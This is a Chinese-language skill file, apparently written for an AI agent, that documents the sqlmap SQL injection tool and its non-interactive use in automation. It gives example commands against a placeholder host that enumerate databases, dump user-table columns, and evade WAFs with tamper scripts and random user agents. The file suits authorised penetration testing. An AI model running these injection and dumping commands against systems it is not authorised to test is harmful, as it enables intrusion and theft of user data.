---
name: sqlmap
description: sqlmap 目标语法、非交互式执行及常见验证/枚举工作流
---

# sqlmap CLI 使用手册

官方文档：
- https://github.com/sqlmapproject/sqlmap/wiki/usage
- https://sqlmap.org

标准语法：
`sqlmap -u "<target_url_with_params>" [options]`

高信号标志：
- `-u, --url <url>` 目标 URL
- `-r <request_file>` 原始 HTTP 请求输入
- `-p <param>` 测试特定参数
- `--batch` 非交互模式
- `--level <1-5>` 测试深度
- `--risk <1-3>` 载荷风险配置
- `--threads <n>` 并发数
- `--technique <letters>` 技术选择
- `--forms` 从目标页面解析并测试表单
- `--cookie <cookie>` 和 `--headers <headers>` 认证上下文
- `--timeout <seconds>` 和 `--retries <n>` 传输稳定性
- `--tamper <scripts>` WAF/输入过滤绕过
- `--random-agent` 随机化 User-Agent
- `--ignore-proxy` 绕过配置的代理
- `--dbs`, `-D <db> --tables`, `-D <db> -T <table> --columns`, `-D <db> -T <table> -C <cols> --dump`
- `--flush-session` 清除缓存的扫描状态

自动化场景下的安全基线：
`sqlmap -u "https://target.tld/item?id=1" -p id --batch --level 2 --risk 1 --threads 5 --timeout 10 --retries 1 --random-agent`

常用模式：
- 基线注入检查：
  `sqlmap -u "https://target.tld/item?id=1" -p id --batch --level 2 --risk 1 --threads 5`
- POST 参数测试：
  `sqlmap -u "https://target.tld/login" --data "user=admin&pass=test" -p pass --batch --level 2 --risk 1`
- 表单驱动测试：
  `sqlmap -u "https://target.tld/login" --forms --batch --level 2 --risk 1 --random-agent`
- 枚举数据库：
  `sqlmap -u "https://target.tld/item?id=1" -p id --batch --dbs`
- 枚举数据库中表：
  `sqlmap -u "https://target.tld/item?id=1" -p id --batch -D appdb --tables`
- 导出选定列：
  `sqlmap -u "https://target.tld/item?id=1" -p id --batch -D appdb -T users -C id,email,role --dump`

关键正确性规则：
- 自动化中始终包含 `--batch` 以避免交互式提示。
- 尽可能保持目标参数显式使用 `-p`。
- 请求/配置更改后重新测试时使用 `--flush-session`。
- 从保守开始（`--level 1-2`，`--risk 1`），仅在需要时升级。

使用规则：
- 保持认证上下文（`--cookie`/`--headers`）与手动验证状态对齐。
- 优先使用精确提取（`-D/-T/-C`）而非大范围导出。
- 除非绝对必要，正常执行中不要使用 `-h`/`--help`。

故障恢复：
- 如果结果与手动测试冲突，使用 `--flush-session` 重新运行。
- 如果被过滤/WAF 阻止，降低 `--threads` 并测试定向的 `--tamper` 链。
- 如果初始检测遗漏了可能的注入点，逐步增加 `--level`/`--risk`。

如有疑问，通过 web_search 查询：
`site:github.com/sqlmapproject/sqlmap/wiki/usage sqlmap <flag>`
